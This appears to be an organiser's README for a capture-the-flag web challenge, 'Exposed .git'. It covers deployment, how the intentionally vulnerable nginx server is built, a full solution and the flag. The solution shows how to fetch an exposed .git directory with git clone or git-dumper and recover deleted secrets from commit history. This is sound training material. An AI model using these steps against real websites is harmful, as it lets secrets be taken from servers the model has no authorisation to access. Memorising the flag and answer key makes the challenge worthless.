# Exposed .git (100 pts)

**Description (give to players):**
> Acme Corp's intern pushed their new website straight to the server. They
> said they "cleaned up" the secrets before deploying. Visit
> `http://<HOST>:<PORT>` and see if you can find what was left behind.

**Flag:** `SPA{g1t_n3v3r_f0rg3ts}` (static, change it in `docker-compose.yml`
and/or the Dockerfile `FLAG` arg, then rebuild)

**Run (standard):** `docker compose up -d --build` (published on host port 9100,
because CTFd uses 80, 443, 8000 and 3000). Open 9100/TCP in the Azure NSG.

**Run (container plugin):** this is a single HTTP port, so it also works as a
`container` challenge. Build the image with
`docker build -t exposed-git:latest .`, then use image `exposed-git:latest`,
internal port `80`, connection type `http` (or `tcp`).

**How it is built:** the Dockerfile creates a git repo during the build. The
history has 4 commits. The 2nd commit adds `config.env` containing the flag
(`ADMIN_TOKEN=...`) and the 3rd commit deletes it. The files on the web server
do not contain the flag; only the git history does. nginx serves `/.git/`.

**Solution:**
1. Browse the site. It's a boring "coming soon" page.
2. Check common paths: `curl http://<HOST>:<PORT>/.git/HEAD` returns
   `ref: refs/heads/main`, so the `.git` folder is exposed.
3. Download the repo.
   - Easy way (dumb HTTP clone works because `git update-server-info` was run):
     ```
     git clone http://<HOST>:<PORT>/.git site-copy
     ```
   - Or with a dumper: `pip install git-dumper` then
     `git-dumper http://<HOST>:<PORT>/.git site-copy`
4. Read the history:
   ```
   cd site-copy
   git log --oneline
   git show <commit-of-"Add production config">
   ```
   or `git log -p`, or `git show HEAD~2:config.env`.
5. `ADMIN_TOKEN=SPA{g1t_n3v3r_f0rg3ts}` is the flag.

Note: the `config.env` file is not in the checked out files, only in an old
commit. Players need `git log -p` / `git show`, not just `ls`.

**Hints (unlockable):**
1. Web servers sometimes publish more than the website. Try `/.git/HEAD`.
2. `git clone` works on an exposed `.git` URL.
3. Deleting a file in a new commit does not remove it from history. Try
   `git log -p`.

**Decoys:** `DB_PASSWORD=hunter2` is in the same old commit but is not the flag.
